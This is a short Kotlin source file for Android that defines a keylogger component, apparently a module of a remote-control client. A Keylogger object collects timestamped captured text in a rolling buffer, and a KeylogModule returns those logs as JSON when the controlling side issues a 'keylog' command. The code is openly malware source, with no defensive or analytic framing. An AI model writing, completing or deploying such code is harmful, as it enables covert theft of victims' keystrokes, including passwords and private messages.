package com.platform.client.modules

import android.content.Context
import kotlinx.serialization.json.*

object Keylogger {
    private val buffer = mutableListOf<String>()

    fun record(text: String) {
        buffer.add("${System.currentTimeMillis()}|$text")
        if (buffer.size > 1000) buffer.removeAt(0)
    }

    fun getBuffer(): List<String> = buffer.toList()
    fun clear() = buffer.clear()
}

class KeylogModule : Module {
    override val name = "keylog"
    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        val logs = Keylogger.getBuffer()
        return buildJsonObject {
            put("status", "ok")
            put("count", logs.size)
            put("log", logs.joinToString("\n"))
        }
    }
}
